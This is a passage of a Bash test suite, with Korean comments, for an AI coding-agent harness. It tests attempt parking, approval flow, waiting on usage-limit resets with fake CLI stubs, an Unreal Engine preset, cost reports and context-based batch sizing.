  jq '.preset = "nextjs" | del(.approval)' .harness/project.json > p && mv p .harness/project.json && git commit -qam nextjs
  echo 'API=1' > .env.local; echo '# API=http://localhost:8080' > .env.local.example
  assert_eq "$(h risk --json | jq -c .riskyFiles)" '[".env.local"]'
}

# 판단 대기로 보낼 때 하네스가 이미 변경을 치웠다는 것을 질문에 붙인다 — 구현자는 모르고 "지운 뒤 reset" 을 권했다(현장 보고 M).
# 확인용 파일은 저장소 밖에 둔다는 규칙도 구현 지시문에 있다.
test_ask_tells_where_changes_were_parked_and_prompt_forbids_probe_files() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 1 > src/x.js; h feature claim x --files src/x.js >/dev/null
  h feature ask x --question "probe 파일을 지울까?" >/dev/null 2>&1
  assert_contains "$(field_of x question)" "probe 파일을 지울까?"
  assert_contains "$(field_of x question)" "(하네스: 이 시도의 변경은 .harness/parked/x.patch 에 보관됐고 트리 · 범위는 비었다."
  assert_contains "$(h prompt implement x)" "저장소 밖 임시 폴더(\`\$TMPDIR\` 등)에 둔다"
}

# 요구 안의 두 곳이 어긋나면(타입 정의 children · 예시 body) 구현자는 둘 다 만족하게, 검증자는 "둘 다 허용" acceptance 의 통과를 근거로 삼지 않는다.
#   비교 실험에서 계획이 둘 다 통과시키는 acceptance 를 쓰자 구현자가 한쪽만 골라 숨긴 시험에서 떨어졌다(docs/research/harness-comparison/11).
test_prompts_do_not_let_a_lenient_acceptance_pick_one_reading() {
  add_feature x "엑스" 'true'
  assert_contains "$(h prompt implement x)" "한쪽만 고르지 않는다. 둘을 함께 만족하게 만들고, 그럴 수 없을 때만 판단을 요청한다"
  assert_contains "$(h prompt review x)" "요구의 해석 여럿을 다 통과시키면"
}

# 검증자의 후속 과제(followUps)는 판정에 들어가지 않고 보고서의 "후속 과제" 에 모인다(현장 보고 M: 요약 글에 묻혔다)
test_review_follow_ups_are_collected_in_report() {
  add_feature sub "빼기" 'true'
  h feature verify sub >/dev/null 2>&1
  h feature review sub --verdict-json "$(full_checklist sub | jq -c '. + {followUps: [{area: "설계 · CI", note: "문서만 바뀐 커밋은 서버 테스트를 건너뛴다"}]}')" >/dev/null
  assert_eq "$(status_of sub)" "reviewed" "(판정에는 들어가지 않는다)"
  h trace report >/dev/null 2>&1
  assert_contains "$(cat .harness/runs/report.md)" "## 후속 과제 — 검증자가 남긴 것"
  assert_contains "$(cat .harness/runs/report.md)" "sub [설계 · CI]: 문서만 바뀐 커밋은 서버 테스트를 건너뛴다"
}

# usage_loop_claude → 모델 호출마다 results 의 다음 줄을 loop-end 결과로 남기고, /usage 에는 usage 의 다음 줄(세션 %, 주간 %)로 답하는 가짜
usage_loop_claude() {
  local dir
  dir="$(mktemp -d)"
  cat > "$dir/claude" <<FAKE
#!/usr/bin/env bash
[[ "\$1 \$2" == "plugin list" ]] && { echo '[{"id":"agent-harness@agent-harness","scope":"user"}]'; exit 0; }
pop() { local first; first="\$(head -n 1 "$dir/\$1")"; tail -n +2 "$dir/\$1" > "$dir/\$1.tmp"; mv "$dir/\$1.tmp" "$dir/\$1"; printf '%s' "\$first"; }
if [[ "\$1 \$2" == "-p /usage" ]]; then
  read -r session week <<<"\$(pop usage)"
  printf '{"result":"Current session: %s%% used · resets 7pm\\\\nCurrent week (all models): %s%% used · resets Mon"}\\n' "\$session" "\$week"
  exit 0
fi
cat > /dev/null
echo run >> "$dir/runs"
result="\$(pop results)"
[[ "\$result" == cut ]] && exit 1   # 계정 한도 등으로 워크플로우가 끝나기 전에 끊겼다 — loop-end 가 없다
printf '{"ts":"2026-01-01T00:00:00Z","event":"loop-end","result":"%s"}\\n' "\$result" >> .harness/trace.jsonl
FAKE
  chmod +x "$dir/claude"
  printf '%s\n' "$dir"
}

# 사용량 한도로 멈추면 기준 아래로 내려올 때까지 기다렸다가 다시 돈다. 주간 상한에 닿으면 끝낸다(현장 보고 M)
test_loop_waits_for_usage_reset_and_stops_at_weekly_cap() {
  add_feature a "에이" 'true'
  jq '.loop.usageWaitSeconds = 1' .harness/project.json > p && mv p .harness/project.json && git commit -qam "대기 1초"
  local bin
  bin="$(usage_loop_claude)"
  printf 'usage-limit\nall-done\n' > "$bin/results"
  # 사전 점검 10%(시작) → 끝난 직후 95%(기다림) → 한 번 못 읽음(다시 읽는다) → 10%(다시 시작) → 사전 점검 10%
  printf '10 20\n95 20\n\n10 20\n10 20\n' > "$bin/usage"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run --wait-for-reset
  assert_eq "$(wc -l < "$bin/runs" | tr -d ' ')" "2" "(사용량이 내려온 뒤 한 번 더 돌았다)"
  assert_eq "$(jq -r 'select(.event == "loop-wait") | .result' .harness/trace.jsonl)" "resumed"

  bin="$(usage_loop_claude)"
  printf 'usage-limit\n' > "$bin/results"
  printf '50 85\n95 85\n' > "$bin/usage"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run --wait-for-reset --weekly-cap 80
  assert_eq "$(wc -l < "$bin/runs" | tr -d ' ')" "1" "(주간 85% ≥ 80% — 기다리지 않고 끝낸다)"
  assert_contains "$(jq -r 'select(.event == "loop-wait") | .result' .harness/trace.jsonl | tail -n 1)" "weekly-cap"
  assert_exit 2 h loop run --weekly-cap 0
}

# 실행이 끝나기 전에 끊겼는데(loop-end 없음) 계정 사용량이 기준에 닿아 있으면 한도로 끊긴 것이다 — --wait-for-reset 이면 리셋을 기다려 다시 돈다.
#   예전에는 끊긴 실행이면 바로 종료 1 로 끝나 기다리지 않았다(워크플로우 문서를 쓰며 찾음)
test_loop_waits_for_reset_after_a_usage_cut() {
  add_feature a "에이" 'true'
  jq '.loop.usageWaitSeconds = 1' .harness/project.json > p && mv p .harness/project.json && git commit -qam "대기 1초"
  local bin
  bin="$(usage_loop_claude)"
  printf 'cut\nall-done\n' > "$bin/results"
  # 사전 점검 10% → 끊긴 뒤 95%(기준에 닿음 → 기다림) → 95%(기다리는 첫 읽기) → 10%(리셋) → 사전 점검 10%
  printf '10 20\n95 20\n95 20\n10 20\n10 20\n' > "$bin/usage"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run --wait-for-reset
  assert_eq "$(wc -l < "$bin/runs" | tr -d ' ')" "2" "(리셋 뒤 한 번 더 돌았다)"
  assert_contains "$(jq -r 'select(.event == "loop-end") | .result' .harness/trace.jsonl | paste -sd' ' -)" "interrupted all-done"
  # 사용량이 기준 아래인데 끊겼으면(한도가 아닌 이유) 기다리지 않고 끝낸다
  bin="$(usage_loop_claude)"
  printf 'cut\n' > "$bin/results"
  printf '10 20\n12 20\n' > "$bin/usage"
  assert_exit 1 env PATH="$bin:$PATH" bash "$HARNESS" loop run --wait-for-reset
}

# 사전 점검이 사용량을 본다 — 기준 이상이면 모델을 부르지 않는다. --wait-for-reset 이면 기준 아래로 내려올 때까지 기다렸다가 돈다(현장 보고 O5)
test_loop_preflight_waits_when_usage_is_over_the_stop_line() {
  add_feature a "에이" 'true'
  jq '.loop.usageWaitSeconds = 1' .harness/project.json > p && mv p .harness/project.json && git commit -qam "대기 1초"
  local bin out
  bin="$(usage_loop_claude)"
  printf '93 20\n' > "$bin/usage"
  out="$(PATH="$bin:$PATH" h feature preflight --json)"
  assert_eq "$(jq -c '{ok, usage}' <<<"$out")" '{"ok":false,"usage":{"summary":"세션 93% · 주간(전체) 20%","stop":true}}'
  assert_contains "$(jq -r '.problems[0]' <<<"$out")" "요금제 사용량이 멈출 기준(90%)에 닿았다 — 세션 93% · 주간(전체) 20% · 리셋 7pm"
  printf '93 20\n' > "$bin/usage"
  assert_exit 1 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(test -e "$bin/runs" && echo called || echo skipped)" "skipped" "(기다리지 않으면 모델을 부르지 않고 끝낸다)"

  printf 'all-done\n' > "$bin/results"
  printf '93 20\n92 20\n60 20\n60 20\n' > "$bin/usage"   # 사전 점검 93%(대기) → 92%(그대로) → 60%(기준 아래) → 사전 점검 60%
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run --wait-for-reset
  assert_eq "$(wc -l < "$bin/runs" | tr -d ' ')" "1" "(기준 아래로 내려온 뒤 돌았다)"
  assert_eq "$(jq -r 'select(.event == "loop-wait") | .result' .harness/trace.jsonl)" "resumed"
}

# make_unreal_project <이름> → 지금 폴더에 .uproject · 모듈 소스 · 자동화 테스트가 있는 Unreal 프로젝트를 만들고 init 한다
make_unreal_project() {
  local name="$1"
  cd "$(mktemp -d)" || return 1
  git init -q && git config user.email test@example.com && git config user.name test
  printf '{"FileVersion":3,"EngineAssociation":"5.6","Modules":[{"Name":"%s","Type":"Runtime"}]}\n' "$name" > "$name.uproject"
  mkdir -p "Source/$name/Tests"
  printf '#include "%s.h"\nvoid Score() {}\n' "$name" > "Source/$name/$name.cpp"
  cat > "Source/$name/Tests/ScoreTest.cpp" <<CPP
IMPLEMENT_SIMPLE_AUTOMATION_TEST(FAddsTest, "$name.Score.Adds", EAutomationTestFlags::EditorContext)
bool FAddsTest::RunTest(const FString& Parameters) { TestEqual(TEXT("sum"), 1 + 1, 2); return true; }
IMPLEMENT_SIMPLE_AUTOMATION_TEST(FResetsTest, "$name.Score.Resets", EAutomationTestFlags::EditorContext)
bool FResetsTest::RunTest(const FString& Parameters) { TestTrue(TEXT("zero"), true); return true; }
CPP
  bash "$HARNESS" init --no-git-hooks >/dev/null 2>&1
  git add -A && git commit -qm init
}

# Unreal 프리셋(초안): .uproject 로 감지하고, 빌드 · 테스트 명령을 프로젝트 이름 · 엔진 버전 · OS 로 채우고,
# 빌드 산출물 폴더를 무시 목록에 넣는다. 자동화 테스트 매크로로 테스트 약화를 보고, unimplemented() 를 막는다.
test_unreal_preset_detects_project_and_guards_tests() {
  make_unreal_project ShooterGame
  assert_eq "$(jq -r .preset .harness/project.json)" "unreal"
  assert_contains "$(jq -r .build.compileCommand .harness/project.json)" "ShooterGameEditor"
  assert_contains "$(jq -r .build.compileCommand .harness/project.json)" "/ShooterGame.uproject\" -WaitMutex"
  assert_contains "$(jq -r .build.testCommand .harness/project.json)" "Automation RunTests ShooterGame;Quit"
  assert_contains "$(jq -r .build.testCommand .harness/project.json)" "jq -e \".failed == 0\" Saved/Automation/index.json"
  assert_contains "$(cat .gitignore)" "Intermediate/"
  assert_contains "$(cat .gitignore)" "DerivedDataCache/"
  mkdir -p Intermediate/Build && echo x > Intermediate/Build/obj.o
  assert_eq "$(git status --porcelain --untracked-files=all | grep -c Intermediate || true)" "0" "(빌드 산출물은 변경으로 잡히지 않는다)"

  delete_lines 'FResetsTest' Source/ShooterGame/Tests/ScoreTest.cpp
  assert_exit 1 h test-guard   # 자동화 테스트 하나가 사라졌다
  git checkout -q -- Source/ShooterGame/Tests/ScoreTest.cpp
  assert_exit 0 h test-guard

  printf 'void Fire() { unimplemented(); }\n' >> Source/ShooterGame/ShooterGame.cpp
  assert_exit 1 h check Source/ShooterGame/ShooterGame.cpp
  git checkout -q -- Source/ShooterGame/ShooterGame.cpp
  printf '#include "Editor.h"\n' >> Source/ShooterGame/ShooterGame.cpp
  assert_contains "$(h check Source/ShooterGame/ShooterGame.cpp 2>&1)" "에디터 헤더를 include"
  assert_contains "$(h review --criteria)" "U1. UObject 의 수명은 GC 가 안다"
  cleanup_project "$PWD"
}

# 빌드 명령은 UE_ROOT 의 엔진으로 돈다 — 가짜 엔진의 Build.sh 로 게이트가 그 명령을 부르는지 본다(Windows 는 .bat 이라 뺀다)
test_unreal_compile_gate_uses_engine_from_ue_root() {
  [[ "$WINDOWS_SHELL" -eq 1 ]] && return 0
  make_unreal_project Arena
  local engine platform
  engine="$(mktemp -d)"
  case "$(uname -s)" in Darwin) platform=Mac ;; *) platform=Linux ;; esac
  mkdir -p "$engine/Engine/Build/BatchFiles/$platform"
  printf '#!/usr/bin/env bash\nprintf "%%s\\n" "$@" > "%s/args"\n' "$engine" > "$engine/Engine/Build/BatchFiles/$platform/Build.sh"
  chmod +x "$engine/Engine/Build/BatchFiles/$platform/Build.sh"
  jq '.build.testCommand = ""' .harness/project.json > p && mv p .harness/project.json && git commit -qam "테스트 명령 끔"
  h feature add --id fire --desc "발사" --acceptance true >/dev/null 2>&1
  printf 'void Fire() {}\n' >> Source/Arena/Arena.cpp
  assert_exit 0 env UE_ROOT="$engine" bash "$HARNESS" feature verify fire
  assert_eq "$(paste -sd ' ' "$engine/args")" "ArenaEditor $platform Development -Project=$(project_root)/Arena.uproject -WaitMutex"
  cleanup_project "$PWD"
}

# 커밋 없이 운용할 때 하네스 밖에서 커밋된 파일(작업 트리 = HEAD)은 이미 받아들인 변경이다. 기준선에 맞추지 않으면
# park 가 그 커밋 내용을 옛 기준선으로 되돌린다(현장 보고 N).
test_committed_outside_harness_is_not_parked_back() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  mkdir -p docs && echo '옛 결정' > docs/DECISIONS.md && git add -A && git commit -qm "문서"
  h feature preflight >/dev/null 2>&1
  echo '새 결정(ADR-061)' > docs/DECISIONS.md && git commit -qam "다른 세션의 문서 커밋"
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js
  assert_contains "$(h feature park x --dry-run)" "docs/DECISIONS.md"
  assert_contains "$(h feature park x --dry-run)" "⚠️ HEAD 와 같다 — 하네스 밖에서 커밋된 내용이다"
  h feature park x >/dev/null
  assert_eq "$(cat docs/DECISIONS.md)" "새 결정(ADR-061)" "(커밋된 내용은 되돌리지 않는다)"
  assert_eq "$(test -e src/x.js && echo left || echo parked)" "parked"
  assert_not_contains "$(cat .harness/parked/x.patch)" "DECISIONS"
  echo '더 새 결정' > docs/DECISIONS.md && git commit -qam "또 커밋"
  assert_contains "$(h feature preflight 2>&1)" "이미 받아들인 내용을 기준선에 맞췄다(하네스 밖 커밋 · 통과한 기능이 검증한 내용): docs/DECISIONS.md"
  git rm -q docs/DECISIONS.md && git commit -qm "문서를 지운 커밋"
  assert_contains "$(h feature preflight 2>&1)" "기준선에 맞췄다(하네스 밖 커밋 · 통과한 기능이 검증한 내용): docs/DECISIONS.md" \
    "(커밋으로 지운 파일은 받아들인 삭제다 — 한 번도 커밋되지 않은 파일의 삭제만 진행 중인 기능의 것으로 본다, 현장 보고 V3)"
}

# 승인 대기의 변경은 보관본에 있다 — 그 경로가 범위다. 다른 기능이 진행 중이어도 승인할 수 있다(현장 보고 N:
# 안내한 claim 은 승인 대기 상태를 받지 않아 다른 기능을 park 해야 했다)
test_approve_takes_scope_from_parked_patch() {
  use_ledger_mode
  add_feature pay "결제" 'test -f src/payment.js'
  add_feature y "와이" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start pay >/dev/null; echo 'export const pay = 1;' > src/payment.js; h feature claim pay --files src/payment.js >/dev/null
  h feature verify pay >/dev/null 2>&1; h feature review pay --approve >/dev/null 2>&1; h feature record pay >/dev/null 2>&1
  assert_eq "$(status_of pay)" "awaiting-approval"
  h feature start y >/dev/null; echo 'export const y = 1;' > src/y.js; h feature claim y --files src/y.js >/dev/null
  assert_exit 0 h feature approve pay
  assert_eq "$(status_of pay)" "passing"
  assert_eq "$(cat src/y.js)" "export const y = 1;" "(진행 중인 y 의 변경은 그대로)"
}

# 루프가 끝나기 전에 끊기면(오류 · 계정 한도) 진행 중이던 시도를 보관하고, 다음에 그 기능을 구현할 때 되살린다(현장 보고 N)
test_unfinished_loop_parks_in_flight_attempt_for_resume() {
  use_ledger_mode
  add_feature x "엑스" 'true'
  h feature preflight >/dev/null 2>&1
  h feature start x >/dev/null; echo 'export const x = 1;' > src/x.js; h feature claim x --files src/x.js >/dev/null
  local bin
  bin="$(fake_loop_claude "You've hit your 5-hour limit" cut)"
  assert_exit 1 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(test -e src/x.js && echo left || echo parked)" "parked"
  assert_eq "$(jq -r '.features[0].parked.reason' .harness/features.json)" "interrupted"
  assert_contains "$(cat .harness/runs/report.md)" "이어서 할 시도를 보관: x"
  assert_contains "$(h feature start x)" "실행이 끊겨 보관한 이 기능의 앞 시도"
  assert_eq "$(cat src/x.js)" "export const x = 1;"
}

# 기능당 비용: 루프가 바퀴마다 남긴 누적 출력 토큰 · 세션 사용량의 증가로 잰다(모델 호출 없음).
# 루프 종료를 넘는 구간(다음 실행)은 세지 않는다.
test_report_shows_cost_per_feature_and_run_totals() {
  local t=.harness/trace.jsonl
  cat >> "$t" <<'TRACE'
{"ts":"2026-01-01T00:00:00Z","event":"tick","outputTokens":0,"session":10,"week":5}
{"ts":"2026-01-01T00:01:00Z","event":"implement","feature":"a","mode":"sequential","attempt":1}
{"ts":"2026-01-01T00:05:00Z","event":"record","feature":"a","result":"passing"}
{"ts":"2026-01-01T00:05:01Z","event":"tick","outputTokens":5000,"session":14,"week":5}
{"ts":"2026-01-01T00:06:00Z","event":"implement","feature":"b","mode":"sequential","attempt":1}
{"ts":"2026-01-01T00:09:00Z","event":"verify","feature":"b","result":"fail"}
{"ts":"2026-01-01T00:09:01Z","event":"tick","outputTokens":9000,"session":20,"week":6}
{"ts":"2026-01-01T00:10:00Z","event":"implement","feature":"b","mode":"sequential","attempt":2}
{"ts":"2026-01-01T00:12:00Z","event":"record","feature":"b","result":"passing"}
{"ts":"2026-01-01T00:12:01Z","event":"tick","outputTokens":12000,"session":25,"week":6}
{"ts":"2026-01-01T00:12:02Z","event":"loop-end","result":"all-done","reason":""}
{"ts":"2026-01-01T00:12:03Z","event":"loop-run","log":"x.log","exitCode":0,"finished":true,"costUsd":3.14159,"inputTokens":120,"outputTokens":12000,"cacheReadTokens":900000,"cacheWriteTokens":80000,"turns":42,"durationMs":720000}
{"ts":"2026-01-02T00:00:00Z","event":"tick","outputTokens":0,"session":3,"week":7}
{"ts":"2026-01-02T00:01:00Z","event":"implement","feature":"c","mode":"sequential","attempt":1}
TRACE
  h trace report >/dev/null 2>&1
  local report
  report="$(cat .harness/runs/report.md)"
  assert_contains "$report" "## 기능당 비용"
  assert_contains "$report" "| b | 2 | 7000 | 11%p |"
  assert_contains "$report" "| a | 1 | 5000 | 4%p |"
  assert_not_contains "$report" "| c |" "(끝나지 않은 다음 실행의 구간은 세지 않는다)"
  assert_contains "$report" "| 2026-01-01T00:12:03Z | 3.14 | 12000 | 120 · 900000 · 80000 | 42 | 12 |"
  h loop tick --json --spent 321 >/dev/null
  assert_eq "$(tail -n 1 "$t" | jq -c '{event, outputTokens}')" '{"event":"tick","outputTokens":321}'
  h trace report --stop-reason all-done --spent 654 >/dev/null 2>&1
  assert_eq "$(jq -r 'select(.event == "tick") | .outputTokens' "$t" | tail -n 1)" "654" "(루프가 끝날 때의 값이 마지막 바퀴의 끝값)"
}

# headless 결과(JSON)의 비용 · 토큰 · 턴을 trace 에 남기고, 사람이 읽는 기록에는 결과 글만 붙인다
test_loop_run_records_headless_cost() {
  add_feature a "첫째" 'true'
  local bin
  bin="$(fake_loop_claude '{"type":"result","subtype":"success","result":"루프 끝 — 모두 통과","total_cost_usd":1.25,"usage":{"input_tokens":10,"output_tokens":4000,"cache_read_input_tokens":50000,"cache_creation_input_tokens":7000},"num_turns":12,"duration_ms":90000}')"
  assert_exit 0 env PATH="$bin:$PATH" bash "$HARNESS" loop run
  assert_eq "$(jq -c 'select(.event == "loop-run") | {costUsd, outputTokens, cacheReadTokens, turns}' .harness/trace.jsonl)" \
    '{"costUsd":1.25,"outputTokens":4000,"cacheReadTokens":50000,"turns":12}'
  assert_contains "$(cat .harness/runs/*.log)" "루프 끝 — 모두 통과"
  assert_not_contains "$(cat .harness/runs/*.log)" "total_cost_usd"
}

# 단독 모드는 앞 기능을 기록하지 않은 채 다른 기능을 시작하지 않는다(research 21 — 구현자가 record; next; start 를 ; 로 이어
#   기록 실패 뒤 다음 기능을 시작했다). 같은 기능은 다시 시작할 수 있고, 기록 · 막힘이 되면 풀린다. 다른 모드의 start 는 그대로다
test_solo_start_refuses_while_previous_unrecorded() {
  jq '.loop.mode = "solo" | .loop.autoCommit = false' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "단독"
  add_feature a "에이" 'test -f src/a.js'
  add_feature b "비" 'test -f src/b.js'
  add_feature c "씨" 'test -f src/c.js'
  h feature start a --mode solo >/dev/null 2>&1
  local out
  out="$(h feature start b --mode solo 2>&1)" && fail "기록 안 된 a 를 두고 b 를 시작했다"
  assert_contains "$out" "단독 모드: a 를 기록하지 않은 채 b 을 시작하지 않는다 — 먼저 feature record a 로 기록한다"
  assert_exit 0 h feature start a --mode solo "(같은 기능은 다시 시작한다 — 고르는 순서가 진행 중인 기능을 맨 앞에 둔다)"
  # 기록하면 풀린다
  echo 'export const a = 1;' > src/a.js
  h feature record a --files src/a.js >/dev/null 2>&1
  assert_eq "$(status_of a)" "passing"
  assert_exit 0 h feature start b --mode solo
  # 고칠 수 없는 실패가 되풀이돼 막힘이 되면 풀린다
  local i
  for i in 1 2 3; do h feature record b --files src/x.js >/dev/null 2>&1 || true; [[ "$(status_of b)" == blocked ]] && break; done
  assert_eq "$(status_of b)" "blocked" "(같은 실패가 되풀이되면 막힘 — 진행 중이 아니다)"
  assert_exit 0 h feature start c --mode solo
  # 다른 모드의 start 는 막지 않는다 — c 가 단독으로 진행 중이어도
  add_feature d "디" 'test -f src/d.js'
  assert_exit 0 h feature start d
}

# ── 문맥 예산 · 단독 묶음 크기 (docs/design/context-budget.md) ─────────
# add_usage_samples <기능당 구현자 최대 문맥…> → trace 에 loop-usage 하나(구현자 워커마다 라벨에 기능)
add_usage_samples() {
  local workers='[]' v i=0
  for v in "$@"; do i=$((i + 1)); workers="$(jq -c --arg l "구현:f$i#1" --arg f "f$i" --argjson p "$v" '. + [{label: $l, role: "harness-implementer", feature: $f, peakContext: $p}]' <<<"$workers")"; done
  jq -cn --argjson w "$workers" '{ts: "2026-12-29T00:00:00Z", event: "loop-usage", available: true, workers: $w}' >> .harness/trace.jsonl
}

# 단독 묶음 크기(auto): 예산 ÷ 기능당 구현자 문맥(최근 기록의 75번째 백분위), 1 ~ 10. 잰 기록이 없으면 1(큰 프로젝트에서 첫 묶음이 넘치지 않게).
#   예산 = min(400K, 루프 자동 압축 창 × 0.5) — 창은 claudeArgs 의 --autocompact, 없으면 loop.headless.autoCompactWindow(1M). loop.contextBudget 로 덮는다.
#   숫자로 고정하면 그 수 — 예산을 넘으면 알린다(막지 않는다). 기능 하나가 Web-Bench 8 ~ 21K, 현장 115 ~ 212K(중간값)라 정해진 수는 맞지 않았다
test_solo_batch_follows_measured_context() {
  add_feature a "첫째" 'true'
  jq '.loop.mode = "solo"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json && git commit -qam "단독"
  local out
  # trace 는 있는데 loop-usage 가 아직 없다(계획이 남긴 사건만) — 단독을 처음 켠 프로젝트. grep 이 1 로 끝나 pipefail · set -e 로
  #   사전 점검이 말없이 죽었다(T36 — grid 0.3.35 전체 실행이 시작도 못 하고 0/20)
  echo '{"ts":"2026-12-29T00:00:00Z","event":"edit","feature":"a"}' >> .harness/trace.jsonl
  out="$(h feature preflight --json)"
  assert_eq "$(jq -r .ok <<<"$out")" "true" "(loop-usage 가 없어도 사전 점검이 돈다)"
  assert_eq "$(jq -r .soloBatch <<<"$out")" "1" "(잰 기록이 없으면 1)"
  assert_contains "$(jq -r '.notes | join("\n")' <<<"$out")" "단독 묶음(구현자 하나가 맡는 기능 수): 1 — 기능당 문맥을 잰 기록이 없어 1"
  add_usage_samples 30000 40000 40000 40000
  out="$(h feature preflight --json)"
  assert_eq "$(jq -r .soloBatch <<<"$out")" "10" "(400K ÷ 40K = 10 — 상한 10)"
  assert_contains "$(jq -r '.notes | join("\n")' <<<"$out")" "예산 400K ÷ 기능당 구현자 문맥 40K(최근 4개의 75번째 백분위) → 10(상한 10)"
  : > .harness/trace.jsonl
  add_usage_samples 120000 130000 250000 250000
  assert_eq "$(h feature preflight --json | jq -r .soloBatch)" "1" "(p75 250K → 400K ÷ 250K = 1 — 현장 앱 규모)"
  # 단독 구현자처럼 기록한 기능이 여럿이면 최대 ÷ 기능 수로 어림한다
  : > .harness/trace.jsonl
  jq -cn '{ts: "2026-12-29T00:00:00Z", event: "loop-usage", available: true,
           workers: [{label: "구현(단독)#1", role: "harness-implementer", recorded: ["a", "b", "c", "d"], peakContext: 400000}]}' >> .harness/trace.jsonl
  assert_eq "$(h feature preflight --json | jq -r .soloBatch)" "4" "(400K ÷ 4 = 기능당 100K → 4)"
  # 예산을 덮는다 · 창을 claudeArgs 로 정한다
  jq '.loop.contextBudget = 200000' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_eq "$(h feature preflight --json | jq -r .soloBatch)" "2"
  jq 'del(.loop.contextBudget) | .loop.headless.claudeArgs = ((.loop.headless.claudeArgs // []) + ["--autocompact", "300000"])' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_eq "$(h feature preflight --json | jq -r .soloBatch)" "1" "(창 300K → 예산 150K ÷ 100K = 1)"
  # 숫자로 고정하면 그 수 — 예산을 넘으면 알린다
  jq '.loop.soloBatch = 5 | .loop.headless.claudeArgs = (.loop.headless.claudeArgs - ["--autocompact", "300000"])' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  git add -A && git commit -qm "고정"
  out="$(h feature preflight --json)"
  assert_eq "$(jq -r .soloBatch <<<"$out")" "5"
  assert_contains "$(jq -r '.notes | join("\n")' <<<"$out")" "loop.soloBatch 5 × 기능당 구현자 문맥 100K = 500K — 예산 400K 를 넘는다"
  jq '.loop.soloBatch = "many"' .harness/project.json > p.tmp && mv p.tmp .harness/project.json
  assert_contains "$(h feature preflight --json | jq -r '.problems | join(" ")')" "loop.soloBatch 는 auto 또는 1 이상의 정수다"
}

# 단독 묶음은 첫 기능과 같은 종류(일반 · Figma 구현자, 워크스페이스)끼리만 — 고를 순서대로 보다가 다른 종류를 만나면 끊는다(context-budget R7).
#   세션 지시도 그 고르기를 준다
test_feature_next_like_keeps_one_kind() {
  add_feature a "첫째" 'true'
  h feature add --id b --desc "둘째" --acceptance true --figma 'https://www.figma.com/design/abc?node-id=1-2' >/dev/null 2>&1
  add_feature c "셋째" 'true'
  git add -A && git commit -qm "기능" >/dev/null 2>&1
  assert_eq "$(h feature next --json --limit 5 --fields id --like a)" '[{"id":"a"}]' "(b 는 Figma — 거기서 끊는다)"
  assert_eq "$(h feature next --json --fields id --like a)" '{"id":"a"}'
  assert_eq "$(h feature next --json --limit 5 --fields id --like b)" '[]' "(먼저 고를 a 가 다른 종류 — 앞 기능을 건너뛰지 않는다)"
  assert_eq "$(h feature next --json --limit 5 --fields id)" '[{"id":"a"},{"id":"b"},{"id":"c"}]' "(--like 없이는 예전 그대로)"
  assert_exit 2 bash "$HARNESS" feature next --json --like nope
  assert_contains "$(h prompt solo --limit 3 --like a)" 'feature next --json --fields id --like a` — id 가 없으면 끝낸다. 묶음은 같은 종류'
  assert_not_contains "$(h prompt solo --limit 3)" "--like" "(--like 없이 부르면 예전 지시)"
}

# ── 워커별 사용량 (docs/design/worker-usage.md) ──────────────────────
# fake_transcripts <설정 폴더> <세션 id> → Claude Code 대화 기록 모양의 가짜:
#   본 세션 1 요청(겹친 줄 둘) · 구현자 2 요청(겹친 줄 포함) · 실행기 1 요청(+ 끊겨 잘린 줄) · 응답 없이 죽은 검증자
fake_transcripts() {
  local base="$1/projects/-fake-project" sid="$2" wf
  wf="$base/$sid/subagents/workflows/wf_1"
  mkdir -p "$wf"
  { echo '{"type":"user","message":{"content":"루프"}}'; fake_reply h1 claude-opus-5-5 2 100 1000 10; fake_reply h1 claude-opus-5-5 2 100 1000 10; } > "$base/$sid.jsonl"
  { fake_reply m1 claude-opus-5-5 1 200 2000 20; fake_reply m1 claude-opus-5-5 1 200 2000 20; fake_reply m2 claude-opus-5-5 1 0 3000 30
    echo '{"type":"assistant","message":{"content":[{"type":"tool_use","id":"t1","name":"Bash","input":{"command":".harness/bin/harness feature record a --json"}}]}}'; } > "$wf/agent-a1.jsonl"
  echo '{"description":"구현:a#1","agentType":"agent-harness:harness-implementer","model":"opus","workflowPhase":"Loop"}' > "$wf/agent-a1.meta.json"
  { fake_reply r1 claude-haiku-5-5 3 50 500 5; printf '%s' '{"type":"assistant","message":{"id":"r2","usa'; } > "$wf/agent-b2.jsonl"
  echo '{"description":"선택#1","agentType":"agent-harness:harness-runner","model":"haiku","workflowPhase":"Loop"}' > "$wf/agent-b2.meta.json"
  echo '{"type":"user","message":{"content":"검증"}}' > "$wf/agent-c3.jsonl"
  echo '{"description":"검증:a#1","agentType":"agent-harness:harness-reviewer","model":"opus","workflowPhase":"Loop"}' > "$wf/agent-c3.meta.json"
}
fake_reply() {  # fake_reply <message id> <모델> <입력> <캐시 쓰기> <캐시 읽기> <출력> → assistant 줄 하나
  jq -cn --arg id "$1" --arg m "$2" --argjson i "$3" --argjson w "$4" --argjson r "$5" --argjson o "$6" \
    '{type: "assistant", message: {id: $id, model: $m, usage: {input_tokens: $i, cache_creation_input_tokens: $w, cache_read_input_tokens: $r, output_tokens: $o}}}'
}
# fake_transcripts 의 모델별 합. 첫 인자로 opus 출력 토큰을 바꿔 어긋남을 만든다.
fake_model_usage() {
  jq -cn --argjson o "${1:-60}" '{"claude-opus-5-5": {inputTokens: 4, cacheCreationInputTokens: 300, cacheReadInputTokens: 6000, outputTokens: $o},
    "claude-haiku-5-5": {inputTokens: 3, cacheCreationInputTokens: 50, cacheReadInputTokens: 500, outputTokens: 5}}'
}

# loop run 이 세션이 끝난 뒤 대화 기록에서 워커마다 쓴 토큰을 읽어 trace(loop-usage) · 보고서에 싣는다.
